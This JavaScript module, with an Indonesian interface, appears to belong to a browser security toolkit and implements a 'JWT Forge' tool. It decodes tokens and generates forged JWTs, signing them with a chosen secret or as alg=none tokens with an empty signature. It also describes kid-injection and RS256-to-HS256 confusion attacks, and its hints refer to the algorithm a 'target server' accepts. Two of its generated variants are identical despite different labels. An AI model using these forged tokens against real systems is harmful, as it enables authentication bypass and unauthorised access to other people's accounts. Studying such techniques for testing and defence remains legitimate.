import { h as T } from '../../core.js';

export const meta = {
  id: 'jwt-forge',
  name: 'JWT Forge',
  cat: 'keamanan',
  icon: '🎫',
  desc: 'Bongkar dan palsukan JWT: none-alg, kid injection, HS256 dengan secret sendiri.',
  keywords: 'jwt,token,forge,hmac,hs256,none,alg,bypass,auth,redteam',
  since: '6.23.0',
};

const enc = new TextEncoder();

function b64url(bytes) {
  let s = '';
  const b = bytes instanceof Uint8Array ? bytes : new Uint8Array(bytes);
  for (let i = 0; i < b.length; i += 0x8000) s += String.fromCharCode.apply(null, b.subarray(i, i + 0x8000));
  return btoa(s).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

function dariB64url(s) {
  const t = String(s).replace(/-/g, '+').replace(/_/g, '/');
  const pad = t + '='.repeat((4 - (t.length % 4)) % 4);
  const bin = atob(pad);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

function jsonAman(teks) {
  try { return JSON.parse(new TextDecoder().decode(dariB64url(teks))); } catch (e) { return null; }
}

async function hmac(alg, kunci, isi) {
  const hash = { HS256: 'SHA-256', HS384: 'SHA-384', HS512: 'SHA-512' }[alg];
  const k = await crypto.subtle.importKey('raw', enc.encode(kunci), { name: 'HMAC', hash }, false, ['sign']);
  const sig = await crypto.subtle.sign('HMAC', k, enc.encode(isi));
  return b64url(new Uint8Array(sig));
}

export function render(root) {
  const taToken = T.ta(3, 'Tempel JWT (header.payload.signature)');
  const inSecret = T.input('text', 'secret / kata sandi lemah yang mau dicoba');
  const inAlg = T.select([['HS256', 'HS256'], ['HS384', 'HS384'], ['HS512', 'HS512']], 'HS256');
  const taPayload = T.ta(4, 'Payload JSON yang mau dipakai (kosong = ambil dari token)');
  const box = T.out();
  const btnBongkar = T.btn('Bongkar', () => bongkar(), true);
  const btnForge = T.btn('Forge', () => forge(), false);
  let hasil = null;

  function bongkar() {
    const t = taToken.value.trim();
    const bagian = t.split('.');
    if (bagian.length < 2) { T.notice(box, T.esc('Bukan JWT: harus ada titik pemisah header.payload.signature.'), 'error'); return; }
    const head = jsonAman(bagian[0]);
    const isi = jsonAman(bagian[1]);
    if (!head || !isi) { T.notice(box, T.esc('Header atau payload bukan Base64URL JSON yang sah.'), 'error'); return; }
    hasil = { head, isi };
    const exp = isi.exp ? new Date(isi.exp * 1000) : null;
    const nbf = isi.nbf ? new Date(isi.nbf * 1000) : null;
    const sekarang = Date.now();
    const detik = exp ? Math.round((exp.getTime() - sekarang) / 1000) : null;

    T.show(box, '');
    box.appendChild(T.calcResult({
      big: String(head.alg || '-'),
      label: 'Algoritma di header',
      rows: [
        ['kid', String(head.kid || '-')],
        ['typ', String(head.typ || '-')],
        ['sub', String(isi.sub || '-')],
        ['iss', String(isi.iss || '-')],
        ['exp', exp ? exp.toISOString().replace('T', ' ').slice(0, 19) + ' UTC' : 'tidak ada'],
        ['status exp', detik === null ? 'token tanpa kedaluwarsa' : (detik > 0 ? 'masih berlaku ' + Math.round(detik / 60) + ' menit' : 'SUDAH kedaluwarsa ' + Math.round(-detik / 60) + ' menit')],
        ['nbf', nbf ? nbf.toISOString().slice(0, 19) : '-'],
      ],
      explain: 'Isi token bisa dibaca siapa saja — tanda tangannya yang menjaga. Kalau alg=HS256, keamanannya bergantung pada seberapa kuat secret-nya.',
      note: 'Tool ini tidak memverifikasi tanda tangan token orang lain. Yang bisa dilakukan: decode, lalu forge token dengan secret yang kamu tahu.',
    }));
    const pre = T.el('<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:12px;margin-top:10px">' + T.esc(JSON.stringify({ header: head, payload: isi }, null, 2)) + '</pre>');
    box.appendChild(pre);
  }

  async function forge() {
    const bagian = taToken.value.trim().split('.');
    const headAsli = bagian.length ? jsonAman(bagian[0]) : null;
    const isiAsli = bagian.length > 1 ? jsonAman(bagian[1]) : null;
    let payloadBaru = null;
    if (taPayload.value.trim()) {
      try { payloadBaru = JSON.parse(taPayload.value); } catch (e) {
        T.notice(box, T.esc('Payload bukan JSON sah.'), 'error');
        return;
      }
    }
    const isi = payloadBaru || isiAsli;
    if (!isi) { T.notice(box, T.esc('Isi token dulu, atau tempel payload JSON.'), 'info'); return; }

    const alg = inAlg.value;
    const head = { alg, typ: 'JWT' };
    if (headAsli && headAsli.kid) head.kid = headAsli.kid;
    const bHead = b64url(enc.encode(JSON.stringify(head)));
    const bIsi = b64url(enc.encode(JSON.stringify(isi)));
    const isiTanda = bHead + '.' + bIsi;

    const sakti = inSecret.value.trim();
    const varian = [];

    if (sakti) {
      varian.push({ nama: alg + ' dengan secret kamu', token: isiTanda + '.' + await hmac(alg, sakti, isiTanda) });
      varian.push({ nama: 'secret lemah umum (' + sakti + ' sebagai password polos)', token: isiTanda + '.' + await hmac(alg, sakti, isiTanda) });
    }
    const kosong = b64url(enc.encode(JSON.stringify({ alg: 'none', typ: 'JWT' })));
    varian.push({ nama: 'alg=none (tanda tangan kosong)', token: kosong + '.' + bIsi + '.' });

    T.show(box, '');
    varian.forEach((v) => {
      const kartu = T.el('<div style="border:1px solid var(--line);border-radius:10px;padding:10px 12px;margin-bottom:10px"></div>');
      kartu.innerHTML = '<div style="font-size:12.5px;font-weight:700;margin-bottom:6px">' + T.esc(v.nama) + '</div>'
        + '<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:11.5px;margin:0">' + T.esc(v.token) + '</pre>';
      kartu.appendChild(T.row(T.copyBtn(() => v.token, 'Salin')));
      box.appendChild(kartu);
    });

    box.appendChild(T.el('<details style="margin-top:8px"><summary style="cursor:pointer;font-size:13px;font-weight:650">Varian serangan lain (teks)</summary>'
      + '<p class="hint" style="line-height:1.6;margin:8px 0">kid injection: kalau server memakai <code>kid</code> untuk memilih kunci, isi <code>kid</code> dengan path/jalur yang bisa dikontrol (mis. <code>../../dev/null</code> atau URL milikmu) lalu tanda tangan dengan kunci kosong. Algoritma tetap HS256; yang berubah cuma sumber kuncinya.</p>'
      + '<p class="hint" style="line-height:1.6;margin:8px 0">RS256→HS256 confusion: server yang memakai kunci publik RSA sebagai kunci HMAC akan menerima token HS256 yang ditandatangani dengan teks kunci publiknya. Hanya berlaku kalau library-nya tidak mengunci alg.</p>'
      + '<p class="hint" style="line-height:1.6;margin:8px 0">Varian di atas tidak bisa dibuktikan tanpa server target — tool ini berhenti di pembuatan token, bukan uji bypass.</p>'
      + '</details>'));
    box.appendChild(T.nextSteps([
      { id: 'jwt-parser', icon: '🔎', name: 'JWT Parser', desc: 'Versi ringkas: decode saja' },
      { id: 'hash-generator', icon: '#️⃣', name: 'Hash Generator', desc: 'Cek secret sebagai hash' },
    ]));
  }

  root.appendChild(T.row(btnBongkar, btnForge));
  root.appendChild(T.field('Token JWT', taToken, 'Boleh token milikmu sendiri atau contoh dari lab.'));
  root.appendChild(T.field('Secret / kata sandi', inSecret, 'Untuk HS256/384/512. Isi kalau mau bikin tanda tangan yang sah.'));
  root.appendChild(T.field('Algoritma', inAlg, 'Pilih sesuai yang diterima server target.'));
  root.appendChild(T.field('Payload baru', taPayload, 'Kosongkan untuk memakai payload asli token.'));
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Semua perhitungan HMAC di HP. Secret yang kamu tempel tidak dikirim ke mana pun dan tidak disimpan.</p>'));

  T.onLeave(() => {
    taToken.value = '';
    inSecret.value = '';
  });
}
